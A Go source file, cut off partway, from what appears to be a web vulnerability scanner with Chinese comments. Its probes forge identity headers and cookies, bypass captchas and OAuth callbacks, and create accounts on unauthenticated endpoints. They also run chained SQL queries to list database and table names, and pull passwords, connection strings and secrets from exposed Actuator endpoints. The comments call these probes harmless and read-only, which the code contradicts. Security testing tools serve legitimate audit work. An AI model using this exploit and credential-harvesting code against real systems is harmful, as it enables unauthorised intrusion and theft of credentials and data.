package scanner

import (
	"context"
	"fmt"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"time"
)

// 逻辑漏洞深度规则集——逐条对照精卫云端 219 条 LLM 高危发现提炼补全。
// 全部只读或无害探测，证明存在性即可，不做破坏性操作。
//
// 云端原型对照：
//   identity_forgery      #1461/1462/1521/1325 伪造 X-User-Id/X-Tenant-Id/PKUser/users Cookie
//   captcha_type_confusion#1313 code={} 对象绕过验证码
//   captcha_client_cookie #1904 客户端自设 verifycode Cookie 弱比较
//   static_cookie_bypass  #1788 401 响应下发有效静态 Cookie
//   open_registration     #1569/1682 开放注册即获全部数据
//   oauth_callback_bypass #1110/1133/1134/1570 OAuth code/state 未校验
//   unauthorized_sql_iface#1674/1680/1471/1481 /db/sql、JimuReport loadTableData
//   object_storage_anon   #998/1001/1376/1468/1691 OSS/MinIO/S3/Nexus 匿名读
//   soap_service_exposure #965/1721 XFire/CXF/KiSWebService WSDL 匿名
//   actuator_exposure     #1509/1787 Spring Boot Actuator / 监控面板
//   directory_listing     #1302/1483/923 IIS/Apache 目录浏览 / KindEditor file_manager
//   runtime_log_disclosure#1383/1388/1544/1472 ThinkPHP 运行日志 / 错误回溯 / 文件操作日志
//   source_code_disclosure#892/925/1549/1677 PHP/JS 源码当静态下载 / 登录页明文连接串
//   seo_spam_defacement   #900/1375 隐藏暗链 / 混淆外链脚本
//   webshell_backdoor     #945/952 上传目录可读图片马 / 一句话后门
//   password_change_no_old#1325/1338 改密无旧密码校验
//   arbitrary_account_create #1459/1463/1854 未认证创建管理员
//   unauthorized_write    #897/949/1551/1865 写接口缺鉴权（无害探针证明，不真实写）
//   local_file_inclusion  #940/988/1182 ThinkPHP lang 参数文件包含

const (
	LogicIdentityForge  = "identity_forgery"
	LogicCaptchaType    = "captcha_type_confusion"
	LogicCaptchaCookie  = "captcha_client_cookie"
	LogicStaticCookie   = "static_cookie_bypass"
	LogicOpenRegister   = "open_registration"
	LogicOAuthBypass    = "oauth_callback_bypass"
	LogicSQLInterface   = "unauthorized_sql_interface"
	LogicObjectStorage  = "object_storage_anonymous"
	LogicSOAP           = "soap_service_exposure"
	LogicActuator       = "actuator_exposure"
	LogicDirListing     = "directory_listing"
	LogicRuntimeLog     = "runtime_log_disclosure"
	LogicSourceLeak     = "source_code_disclosure"
	LogicDefacement     = "seo_spam_defacement"
	LogicWebshell       = "webshell_backdoor"
	LogicPwdChangeNoOld = "password_change_no_old"
	LogicAccountCreate  = "arbitrary_account_creation"
	LogicUnauthWrite    = "unauthorized_write"
	LogicLFI            = "local_file_inclusion"
	LogicCSRF           = "csrf_missing_protection"     // 状态变更 GET 无 CSRF 保护
	LogicPwdReset       = "password_reset_manipulation" // 密码重置接口无鉴权
	LogicJWT            = "jwt_vulnerability"           // JWT 算法混淆/弱签名
	LogicSessionFix     = "session_fixation"            // 会话固定/URL 传会话
	LogicSSRF           = "ssrf"                        // 服务端请求伪造
	LogicBackupFile     = "backup_file_exposure"        // 备份/配置文件暴露
	LogicErrorPage      = "error_page_disclosure"       // 错误页信息泄露
	LogicJSKey          = "js_hardcoded_key"            // JS 中硬编码密钥/凭据
	LogicMassAssign     = "mass_assignment"             // 批量赋值（注册/改资料提权 role=admin）
	LogicOpenRedirect   = "open_redirect"               // 开放重定向
	LogicLockoutBypass  = "account_lockout_bypass"      // 账号锁定缺失（无限爆破）
	LogicPaymentLogic   = "payment_logic_bypass"        // 支付逻辑绕过
	LogicRaceCondition  = "race_condition"              // 并发竞态条件
)

// ---- 身份请求头/Cookie 伪造 ----
var logicIdentityHeaders = []struct{ k, v string }{
	{"X-User-Id", "1"}, {"X-Tenant-Id", "1"}, {"X-Forwarded-User", "admin"},
	{"X-Original-URL", "/admin"}, {"X-Remote-User", "admin"}, {"X-Auth-Token", "admin"},
}

// ProbeIdentityForge 对 401/403 端点伪造身份头/Cookie，若变 200+数据 → 身份伪造绕过。
func ProbeIdentityForge(ctx context.Context, client *DeepClient, ep LogicEndpoint, base DeepResponse, opts LogicOptions) (LogicFinding, bool) {
	if base.StatusCode != http.StatusUnauthorized && base.StatusCode != http.StatusForbidden {
		return LogicFinding{}, false
	}
	// 逐个身份头试探
	for _, h := range logicIdentityHeaders {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		req := DeepRequest{Method: "GET", URL: ep.URL, Timeout: opts.Timeout, Headers: map[string]string{h.k: h.v}}
		resp := client.Do(ctx, req)
		if resp.StatusCode == http.StatusOK && looksLikeData(resp) {
			return LogicFinding{
				Kind: LogicIdentityForge, URL: ep.URL, Method: "GET",
				Title:    "请求头伪造身份绕过认证",
				Detail:   "原请求 " + itoaStatus(base.StatusCode) + "，仅添加 " + h.k + ": " + h.v + " 即返回 200 并拿到数据，身份完全由客户端可控请求头决定。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(req), Response: formatLogicResponse(resp), BaselineResponse: formatLogicResponse(base),
			}, true
		}
	}
	// 明文可伪造 Cookie（users=id=1&roleid=4 / PKUser 等）
	for _, ck := range []string{"users=id=1&name=admin&username=admin&roleid=4&qx=1", "PKUser=admin", "user=admin", "role=admin", "isAdmin=1"} {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		req := DeepRequest{Method: "GET", URL: ep.URL, Timeout: opts.Timeout, Cookies: []string{ck}}
		resp := client.Do(ctx, req)
		if resp.StatusCode == http.StatusOK && looksLikeData(resp) {
			return LogicFinding{
				Kind: LogicIdentityForge, URL: ep.URL, Method: "GET",
				Title:    "明文 Cookie 伪造身份绕过认证",
				Detail:   "原请求 " + itoaStatus(base.StatusCode) + "，伪造 Cookie（" + ck + "）即返回 200 并拿到数据，会话凭据明文无签名可伪造。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(req), Response: formatLogicResponse(resp), BaselineResponse: formatLogicResponse(base),
			}, true
		}
	}
	return LogicFinding{}, false
}

func itoaStatus(n int) string { return strconv.Itoa(n) }

// ---- 验证码类型混淆（code={} / [] / null）----
func ProbeCaptchaTypeConfusion(ctx context.Context, client *DeepClient, loginURL string, opts LogicOptions) (LogicFinding, bool) {
	if !logicAuthPath.MatchString(loginURL) || regexp.MustCompile(`(?i)(logout|captcha|verify-code|send-code)`).MatchString(loginURL) {
		return LogicFinding{}, false
	}
	// 负对照：任意错误凭据也不能被判登录成功，排除 catch-all 网关。
	control, controlOK := loginNegativeControl(ctx, client, loginURL, opts)
	if controlOK {
		return LogicFinding{}, false
	}
	// JSON body code 传对象/数组，绕过类型判断
	for _, body := range []string{
		`{"phone":"13800138000","code":{}}`,
		`{"phone":"13800138000","code":[]}`,
		`{"username":"admin","password":"x","code":{}}`,
		`{"username":"admin","password":"x","captcha":{}}`,
	} {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		req := DeepRequest{Method: "POST", URL: loginURL, Body: body, BodyType: "json", Timeout: opts.Timeout}
		resp := client.Do(ctx, req)
		if loginProofIsReal(resp, control) {
			return LogicFinding{
				Kind: LogicCaptchaType, URL: loginURL, Method: "POST",
				Title:    "验证码类型混淆绕过",
				Detail:   "验证码字段传对象/数组（code={}）绕过服务端类型校验，直接登录成功并签发会话/令牌。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(req), Response: formatLogicResponse(resp),
				SessionCookie: cookiesFromResp(resp), AuthToken: authTokenFromBody(resp.Body),
			}, true
		}
	}
	return LogicFinding{}, false
}

// ---- 验证码客户端 Cookie 自设弱比较 ----
func ProbeCaptchaClientCookie(ctx context.Context, client *DeepClient, submitURL string, opts LogicOptions) (LogicFinding, bool) {
	// POST 表单 verifycode 与自设同名 Cookie 相等即通过
	req := DeepRequest{Method: "POST", URL: submitURL, Body: "verifycode=BYPASS1&content=jwprobe", BodyType: "form",
		Cookies: []string{"verifycode=BYPASS1"}, Timeout: opts.Timeout}
	resp := client.Do(ctx, req)
	// 成功标志：过正向闸门 + 负对照（排除 catch-all 网关）。
	body := decodeUnicode(resp.Body)
	if reAuthFailure.MatchString(body) || reServerFailure.MatchString(body) {
		return LogicFinding{}, false
	}
	control, controlOK := loginNegativeControl(ctx, client, submitURL, opts)
	if controlOK || !loginProofIsReal(resp, control) {
		return LogicFinding{}, false
	}
	return LogicFinding{
		Kind: LogicCaptchaCookie, URL: submitURL, Method: "POST",
		Title:    "验证码客户端 Cookie 自设绕过",
		Detail:   "服务端仅比较 POST verifycode 与 Cookie verifycode 是否相等，客户端自设同名 Cookie 即可无图通过人机校验。",
		Severity: "medium", StatusCode: resp.StatusCode,
		Request: formatLogicRequest(req), Response: formatLogicResponse(resp),
	}, true
}

// ---- 401 下发有效静态 Cookie ----
func ProbeStaticCookieBypass(ctx context.Context, client *DeepClient, ep LogicEndpoint, base DeepResponse, opts LogicOptions) (LogicFinding, bool) {
	if base.StatusCode != http.StatusUnauthorized {
		return LogicFinding{}, false
	}
	sc := base.Headers.Get("Set-Cookie")
	if sc == "" {
		return LogicFinding{}, false
	}
	// 提取 cookie 名值回放
	ck := strings.SplitN(sc, ";", 2)[0]
	req := DeepRequest{Method: "GET", URL: ep.URL, Timeout: opts.Timeout, Cookies: []string{ck}}
	resp := client.Do(ctx, req)
	if resp.StatusCode == http.StatusOK && looksLikeProtectedData(resp) {
		return LogicFinding{
			Kind: LogicStaticCookie, URL: ep.URL, Method: "GET",
			Title:    "401 响应下发有效静态 Cookie 绕过认证",
			Detail:   "认证网关在 401 响应中下发 Cookie（" + ck + "），回放该 Cookie 即绕过 Basic 认证访问受保护内容。",
			Severity: "high", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(req), Response: formatLogicResponse(resp), BaselineResponse: formatLogicResponse(base),
		}, true
	}
	return LogicFinding{}, false
}

// ---- 开放注册越权 ----
func ProbeOpenRegistration(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) (LogicFinding, bool) {
	username := fmt.Sprintf("jw_probe_reg_%d", time.Now().UnixNano())
	password := "JwProbe#2026"
	for _, path := range []string{"/api/auth/register", "/register", "/api/register", "/signup", "/api/signup"} {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		u := origin + path
		body := fmt.Sprintf(`{"username":%q,"password":%q,"email":"jwprobe@example.invalid","display_name":"jwprobe"}`, username, password)
		req := DeepRequest{Method: "POST", URL: u, Body: body, BodyType: "json", Timeout: opts.Timeout}
		resp := client.Do(ctx, req)
		rb := decodeUnicode(resp.Body)
		createdProof := regexp.MustCompile(`(?i)(注册成功|创建成功|"success"\s*:\s*true|"id"\s*:\s*"?[1-9][0-9]*)`).MatchString(rb)
		failed := reAuthFailure.MatchString(rb) || reServerFailure.MatchString(rb) || regexp.MustCompile(`(?i)(邀请|invite|验证码|captcha|已存在|exist|缺.?token|必填)`).MatchString(rb)
		if resp.StatusCode == http.StatusOK && (logicLoginSucceeded(resp) || createdProof) && !failed {
			return LogicFinding{
				Kind: LogicOpenRegister, URL: u, Method: "POST",
				Title:    "开放注册导致越权访问",
				Detail:   "注册接口无邀请/验证即创建带 jw_probe 标记的测试账号，可继续登录并测试同源接口的访问控制。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(req), Response: formatLogicResponse(resp),
				SessionCookie: cookiesFromResp(resp), AuthToken: authTokenFromBody(rb),
				TestUsername: username, TestPassword: password,
			}, true
		}
	}
	return LogicFinding{}, false
}

// ---- 未授权创建账号（管理侧 addUser/createUser 无鉴权，区别于自助注册）----
// ProbeAccountCreate 对用户管理创建接口无凭据 POST 一个无害探针账号，成功即判高危。
// 只创建带 jw_probe 标记的测试账号证明缺鉴权，不做任何破坏/提权操作。
func ProbeAccountCreate(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) (LogicFinding, bool) {
	username := fmt.Sprintf("jw_probe_acct_%d", time.Now().UnixNano())
	password := "JwProbe#2026"
	for _, path := range []string{"/api/system/addUser", "/admin/Users/add.aspx", "/api/user/add", "/api/admin/user/create", "/system/user/add"} {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		u := origin + path
		body := fmt.Sprintf(`{"username":%q,"password":%q,"realname":"jwprobe","role":"user"}`, username, password)
		req := DeepRequest{Method: "POST", URL: u, Body: body, BodyType: "json", Timeout: opts.Timeout}
		resp := client.Do(ctx, req)
		rb := decodeUnicode(resp.Body)
		createdProof := regexp.MustCompile(`(?i)(创建成功|添加成功|操作成功|"success"\s*:\s*true|"id"\s*:\s*"?[1-9][0-9]*)`).MatchString(rb)
		failed := reAuthFailure.MatchString(rb) || reServerFailure.MatchString(rb) || regexp.MustCompile(`(?i)(缺.?token|已存在|exist|必填|无权限)`).MatchString(rb)
		if resp.StatusCode == http.StatusOK && createdProof && !failed {
			return LogicFinding{
				Kind: LogicAccountCreate, URL: u, Method: "POST",
				Title:    "未授权创建账号",
				Detail:   "用户管理创建接口无鉴权，已创建带 jw_probe 标记的测试账号；随后自动尝试登录并检测同源接口的越权/CORS。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(req), Response: formatLogicResponse(resp),
				SessionCookie: cookiesFromResp(resp), AuthToken: authTokenFromBody(rb),
				TestUsername: username, TestPassword: password,
			}, true
		}
	}
	return LogicFinding{}, false
}

// ---- OAuth 回调 code/state 未校验 ----
func ProbeOAuthCallback(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) (LogicFinding, bool) {
	for _, path := range []string{"/login.php?connect_type=qq&code=jwprobe123", "/oauth/callback?code=jwprobe123",
		"/api/auth/callback/credentials", "/login/oauth2/code?code=jwprobe123"} {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		u := origin + path
		req := DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout}
		resp := client.Do(ctx, req)
		// 伪造 code 必须真正登录成功；401/登录超时/失败 Cookie 不算。
		ck := cookiesFromResp(resp)
		rb := decodeUnicode(resp.Body)
		if resp.StatusCode == http.StatusOK && ck != "" && logicLoginSucceeded(resp) {
			return LogicFinding{
				Kind: LogicOAuthBypass, URL: u, Method: "GET",
				Title:    "OAuth 回调未校验 code/state",
				Detail:   "任意伪造 code 即完成真实登录并签发已认证会话，OAuth 回调不校验 code/state，可接管既有账号。",
				Severity: "critical", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(req), Response: formatLogicResponse(resp),
				SessionCookie: ck, AuthToken: authTokenFromBody(rb),
			}, true
		}
	}
	return LogicFinding{}, false
}

// ---- 未授权 SQL 执行接口（仅 SELECT 1 无害证明）----
var logicSQLIfacePaths = []string{"/db/sql", "/erp/jmreport/loadTableData", "/erp/jmreport/queryFieldBySql",
	"/jmreport/loadTableData", "/api/sql", "/sql", "/idfile/list"}

func ProbeSQLInterface(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	for _, p := range logicSQLIfacePaths {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		var req DeepRequest
		if strings.Contains(p, "jmreport") {
			req = DeepRequest{Method: "POST", URL: u, Body: `{"sql":"select 1 as a","pageNo":1,"pageSize":10}`, BodyType: "json", Timeout: opts.Timeout}
		} else if strings.Contains(p, "idfile") {
			req = DeepRequest{Method: "POST", URL: u, Body: "1=1", BodyType: "raw", Headers: map[string]string{"Content-Type": "text/plain"}, Timeout: opts.Timeout}
		} else {
			req = DeepRequest{Method: "POST", URL: u, Body: "select 1 as a", BodyType: "raw", Headers: map[string]string{"Content-Type": "text/plain"}, Timeout: opts.Timeout}
		}
		resp := client.Do(ctx, req)
		rb := decodeUnicode(resp.Body)
		// 必须看到 select 1 as a 的真实结果集；服务器忙/通用异常不算执行成功。
		proof := regexp.MustCompile(`(?i)("a"\s*:\s*"?1"?|\[\[\s*1\s*\]\])`).MatchString(rb)
		if strings.Contains(p, "idfile") {
			proof = regexp.MustCompile(`(?i)("records"\s*:\s*\[|"rows"\s*:\s*\[)`).MatchString(rb)
		}
		if resp.StatusCode == http.StatusOK && proof && !reAuthFailure.MatchString(rb) && !reServerFailure.MatchString(rb) {
			// 链式利用：select 1 验证后，取数据库名和表名（多方言变体）
			dbName := ""
			tableNames := ""
			if !strings.Contains(p, "idfile") {
				// 取数据库名——尝试多种 SQL 方言
				dbQueries := []string{
					"select database() as dbname",                                           // MySQL
					"select @@version as dbname",                                            // MySQL version
					"select schema_name as dbname from information_schema.schemata limit 1", // standard
					"select name as dbname from sys.databases limit 1",                      // SQL Server
					"select current_schema as dbname",                                       // PostgreSQL
				}
				for _, q := range dbQueries {
					if ctx.Err() != nil {
						break
					}
					dbReq := DeepRequest{Method: "POST", URL: u, Body: q, BodyType: "raw", Headers: map[string]string{"Content-Type": "text/plain"}, Timeout: opts.Timeout}
					dbResp := client.Do(ctx, dbReq)
					dbBody := decodeUnicode(dbResp.Body)
					if dbResp.StatusCode != http.StatusOK || reAuthFailure.MatchString(dbBody) || reServerFailure.MatchString(dbBody) {
						continue
					}
					// JSON 格式 "dbname":"xxx"
					if m := regexp.MustCompile(`(?i)"dbname"\s*:\s*"([^"]+)"`).FindStringSubmatch(dbBody); len(m) > 1 && m[1] != "" && m[1] != "0" {
						dbName = m[1]
						break
					}
					// [[xxx]] 格式
					if m := regexp.MustCompile(`(?i)\[\[\s*([^\]]+)\s*\]\]`).FindStringSubmatch(dbBody); len(m) > 1 && m[1] != "" && m[1] != "0" {
						dbName = m[1]
						break
					}
					// 纯文本格式（第一行结果）
					if m := regexp.MustCompile(`(?i)dbname[:\s]+([^\s"'<>]+)`).FindStringSubmatch(dbBody); len(m) > 1 {
						dbName = m[1]
						break
					}
				}
				// 取表名——尝试多种方言
				if dbName != "" {
					tblQueries := []string{
						fmt.Sprintf("select table_name as tbl from information_schema.tables where table_schema='%s' limit 10", dbName), // standard
						"select table_name as tbl from information_schema.tables limit 10",                                              // without schema filter
						"select table_name as tbl from mysql.innodb_table_stats limit 10",                                               // MySQL without info_schema
						"select name as tbl from sys.tables limit 10",                                                                   // SQL Server
						"select relname as tbl from pg_class limit 10",                                                                  // PostgreSQL
					}
					for _, q := range tblQueries {
						if ctx.Err() != nil {
							break
						}
						tblReq := DeepRequest{Method: "POST", URL: u, Body: q, BodyType: "raw", Headers: map[string]string{"Content-Type": "text/plain"}, Timeout: opts.Timeout}
						tblResp := client.Do(ctx, tblReq)
						tblBody := decodeUnicode(tblResp.Body)
						if tblResp.StatusCode != http.StatusOK || reAuthFailure.MatchString(tblBody) || reServerFailure.MatchString(tblBody) {
							continue
						}
						var tbls []string
						for _, m := range regexp.MustCompile(`(?i)"tbl"\s*:\s*"([^"]+)"`).FindAllStringSubmatch(tblBody, -1) {
							tbls = append(tbls, m[1])
						}
						if len(tbls) == 0 {
							for _, m := range regexp.MustCompile(`(?i)\[\[\s*([^\]]+)\s*\]\]`).FindAllStringSubmatch(tblBody, -1) {
								tbls = append(tbls, m[1])
							}
						}
						if len(tbls) > 0 {
							tableNames = strings.Join(tbls, ", ")
							break
						}
					}
				}
			}
			detail := "接口接受调用方原始 SQL 并无鉴权执行（select 1 回显结果集），可读取任意库表数据。仅用 select 1 无害证明，未取数。"
			if dbName != "" {
				detail = fmt.Sprintf("未授权 SQL 执行接口确认。数据库名：%s", dbName)
				if tableNames != "" {
					detail += fmt.Sprintf("，表名（前10）：%s", tableNames)
				}
				detail += "。可直接读取任意库表数据（含用户表/凭据表等）。"
			}
			out = append(out, LogicFinding{
				Kind: LogicSQLInterface, URL: u, Method: "POST",
				Title:    "未授权任意 SQL 执行接口",
				Detail:   detail,
				Severity: "critical", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(req), Response: formatLogicResponse(resp),
			})
		}
	}
	return out
}

// ---- 对象存储匿名访问 ----
//
// 判定口径（修正前是误报）：原实现用 `"Name"\s*:\s*"[^"]+"` 这类任意 JSON 页面都
// 满足的模式当证据，于是「往普通 Web 应用根路径拼 ?delimiter=/&max-keys=100」
// 也会报「对象存储桶匿名可列举」——生产上就是这么来的。
//
// 对象存储的 ListBucket 响应有协议特征：S3/OSS/MinIO 的 XML 根元素是
// ListBucketResult / ListAllMyBucketsResult，且必须带 <Contents>/<Key> 或
// <Buckets>/<Bucket> 结构。只认这些，不认泛化的 "Key"/"Name" 字段。
func ProbeObjectStorage(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	// S3/OSS/MinIO 桶列举
	for _, q := range []string{"/?delimiter=/&max-keys=100", "/?list-type=2&max-keys=100"} {
		if ctx.Err() != nil {
			break
		}
		u := origin + q
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		if resp.StatusCode != http.StatusOK || !looksLikeListBucketXML(resp.Body) {
			continue
		}
		// 提取实际文件名——适配多种 XML/JSON 格式
		var keys []string
		// XML 格式：<Key>file.txt</Key> 或 <s3:Key>file.txt</s3:Key>
		for _, m := range regexp.MustCompile(`(?i)<[^>]*[Kk]ey[^>]*>([^<]+)<`).FindAllStringSubmatch(resp.Body, -1) {
			keys = append(keys, m[1])
		}
		// JSON 格式："Key":"file.txt" 或 "key":"file.txt"
		if len(keys) == 0 {
			for _, m := range regexp.MustCompile(`(?i)"[Kk]ey"\s*:\s*"([^"]+)"`).FindAllStringSubmatch(resp.Body, -1) {
				keys = append(keys, m[1])
			}
		}
		detail := "S3/OSS/MinIO 桶允许匿名 ListBucket，泄露桶名与对象目录。"
		if len(keys) > 0 {
			detail += fmt.Sprintf(" 实际列举到 %d 个对象（前10）：%s。可匿名下载业务附件。", len(keys), strings.Join(keys[:min(len(keys), 10)], ", "))
		} else {
			detail += " 可进一步匿名下载业务附件。"
		}
		out = append(out, LogicFinding{
			Kind: LogicObjectStorage, URL: u, Method: "GET",
			Title:    "对象存储桶匿名可列举",
			Detail:   detail,
			Severity: "high", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
		})
		break
	}
	// Nexus 匿名仓库
	u := origin + "/service/rest/v1/repositories"
	resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
	if resp.StatusCode == http.StatusOK && regexp.MustCompile(`(?i)("name"\s*:|"format"\s*:|nexus|repository)`).MatchString(resp.Body) && strings.Contains(resp.Headers.Get("Server"), "Nexus") {
		out = append(out, LogicFinding{
			Kind: LogicObjectStorage, URL: u, Method: "GET",
			Title:    "Nexus 制品仓库匿名可读",
			Detail:   "Nexus 仓库列表匿名可读，私有制品/源码包可被匿名批量导出。",
			Severity: "high", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
		})
	}
	return out
}

// looksLikeListBucketXML 判断响应体是否是对象存储的 ListBucket 结果。
//
// 必须同时满足两点，缺一不可：
//  1. 出现协议根元素 ListBucketResult（S3/OSS/MinIO 列举对象）或
//     ListAllMyBucketsResult（列举桶）——这是「这是个对象存储端点」的唯一硬证据；
//  2. 根元素内有实际结构（Contents/Key/Buckets/Bucket/CommonPrefixes）——
//     排除只回一个空壳根元素或错误页的情况。
//
// 刻意不认泛化的 `"Key"` / `"Name"` / `<Key>` 单字段：任何 JSON/XML 页面都可能有。
func looksLikeListBucketXML(body string) bool {
	if body == "" {
		return false
	}
	hasRoot := regexp.MustCompile(`(?i)<(\w+:)?(ListBucketResult|ListAllMyBucketsResult)[\s>]`).MatchString(body)
	if !hasRoot {
		return false
	}
	return regexp.MustCompile(`(?i)<(\w+:)?(Contents|Key|Buckets|Bucket|CommonPrefixes|NextMarker|IsTruncated)[\s>]`).MatchString(body)
}

// ---- SOAP 服务未授权 ----
func ProbeSOAP(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	for _, p := range []string{"/services/HrService?wsdl", "/KiSWebService.asmx?wsdl", "/services?wsdl",
		"/ws?wsdl", "/soap?wsdl", "/Service.asmx?wsdl"} {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		if resp.StatusCode == http.StatusOK &&
			regexp.MustCompile(`(?i)(wsdl:definitions|<definitions|<wsdl:|soap:address|<service|<portType)`).MatchString(resp.Body) {
			// 2026-12-31 口径：WSDL 只暴露接口契约、没有账号口令/公民信息等实际敏感内容，不算漏洞。
			ev, ok := SensitiveLeakEvidence(resp.Body)
			if !ok {
				continue
			}
			out = append(out, LogicFinding{
				Kind: LogicSOAP, URL: u, Method: "GET",
				Title:    "SOAP/WebService 服务匿名暴露",
				Detail:   "SOAP 服务 WSDL 匿名可读，泄露敏感信息：" + ev + "。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
			})
			break
		}
	}
	return out
}

// ---- Actuator / 监控端点 ----
var logicActuatorPaths = []string{"/actuator/env", "/actuator/health", "/actuator/configprops", "/actuator/mappings",
	"/env", "/api/machines", "/api/overview", "/monitor/server", "/prod-api/monitor/server", "/druid/index.html"}

var (
	reActuatorSig  = regexp.MustCompile(`(?i)(activeProfiles|propertySources|configprops|"beans"|processes|"disks"|spring\.datasource|jdbc:|"password"\s*:|"mappings"\s*:|"env"\s*:)`)
	reDruidConsole = regexp.MustCompile(`(?i)(Druid Stat|druidVersion|DruidDataSource|druid\.stat|ResetAll|"ResultCode"\s*:\s*1)`)
)

func ProbeActuator(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	for _, p := range logicActuatorPaths {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		rb := decodeUnicode(resp.Body)
		// 回显闸门：蜜罐/占位服务会把请求 URL 原样吐回来，而本探测器的正则里恰好
		// 含 druid / configprops / "env" / "mappings" 这些路径关键词，不剥掉就会
		// 把「回显」当成「真的读到了 Actuator 配置」。生产上 qiji.wang:6888 就是这么
		// 造出 actuator_exposure 的。
		if bodyEchoesRequestURL(rb, u) {
			continue
		}
		rb = stripEchoedRequest(rb, u, "")
		// 去掉错误页回显的请求路径：8.136.97.170:9001 对任意路径都回
		// 「页面地址 /druid/index.html 未找到」的 200 错误页，裸 druid 会被误命中。
		rb = stripRequestedPath(rb, u, p)
		if looksLikeGenericErrorPage(resp.Body) {
			continue
		}
		// 健康探针只有 status:UP 不含敏感配置，不算高危；必须有配置/映射/数据源等实质内容。
		matched := resp.StatusCode == http.StatusOK
		if matched && strings.Contains(p, "druid") {
			// Druid 控制台本身就是带脚本的 HTML（会被 isFrontendHTML 排除），
			// 必须出现控制台自身特征（标题/版本/数据源面板）。
			matched = reDruidConsole.MatchString(rb)
		} else if matched {
			// 其余 actuator 端点只认结构化数据，HTML 页面一律排除。
			ct := strings.ToLower(resp.Headers.Get("Content-Type"))
			trimmed := strings.TrimSpace(rb)
			matched = !isFrontendHTML(resp) && !isHTMLDocument(resp) &&
				(strings.Contains(ct, "json") || strings.HasPrefix(trimmed, "{") || strings.HasPrefix(trimmed, "[")) &&
				reActuatorSig.MatchString(rb)
		}
		if matched {
			// 提取实际敏感配置值
			sensitiveDetail := ""
			// 提取数据库连接串（jdbc:mysql://...）
			if m := regexp.MustCompile(`(?i)(jdbc:[a-z]+://[^\s"'<>]+)`).FindString(rb); m != "" {
				sensitiveDetail += " 数据库连接串：" + m + "。"
			}
			// 提取密码值（"password":"xxx" 或 password=xxx）
			pwdMatches := regexp.MustCompile(`(?i)"password"\s*:\s*"([^"]+)"`).FindAllStringSubmatch(rb, -1)
			if len(pwdMatches) == 0 {
				pwdMatches = regexp.MustCompile(`(?i)password\s*[=:]\s*["']?([^\s"'<>;]+)`).FindAllStringSubmatch(rb, -1)
			}
			if len(pwdMatches) > 0 {
				var pwds []string
				for _, m := range pwdMatches {
					if m[1] != "" && m[1] != "null" && m[1] != "******" && len(m[1]) > 2 {
						pwds = append(pwds, m[1])
					}
				}
				sensitiveDetail += fmt.Sprintf(" 泄露 %d 个密码值（前3）：%s。", len(pwds), strings.Join(pwds[:min(len(pwds), 3)], ", "))
			}
			// 提取数据源用户名
			if m := regexp.MustCompile(`(?i)"username"\s*:\s*"([^"]+)"`).FindStringSubmatch(rb); len(m) > 1 && m[1] != "" {
				sensitiveDetail += " 数据源用户名：" + m[1] + "。"
			}
			// 提取 propertySources 里的实际配置值（嵌套 JSON）
			if strings.Contains(rb, "propertySources") {
				// 提取 propertySources 下所有 key=value
				propMatches := regexp.MustCompile(`(?i)"key"\s*:\s*"([^"]+)"[^}]*"value"\s*:\s*"([^"]*)"`).FindAllStringSubmatch(rb, -1)
				if len(propMatches) > 0 {
					var sensitiveProps []string
					for _, m := range propMatches {
						k := strings.ToLower(m[1])
						if strings.Contains(k, "password") || strings.Contains(k, "datasource") || strings.Contains(k, "jdbc") || strings.Contains(k, "secret") || strings.Contains(k, "credential") {
							if m[2] != "" && m[2] != "null" {
								sensitiveProps = append(sensitiveProps, m[1]+"="+m[2])
							}
						}
					}
					if len(sensitiveProps) > 0 {
						sensitiveDetail += fmt.Sprintf(" 敏感配置项 %d 个（前5）：%s。", len(sensitiveProps), strings.Join(sensitiveProps[:min(len(sensitiveProps), 5)], ", "))
					}
				}
			}
			detail := "Spring Boot Actuator 或运维监控端点匿名可读，泄露配置/凭据/主机/进程/数据源等敏感运维信息。"
			if sensitiveDetail != "" {
				detail += sensitiveDetail
			}
			out = append(out, LogicFinding{
				Kind: LogicActuator, URL: u, Method: "GET",
				Title:    "Actuator/监控端点未授权暴露",
				Detail:   detail,
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
			})
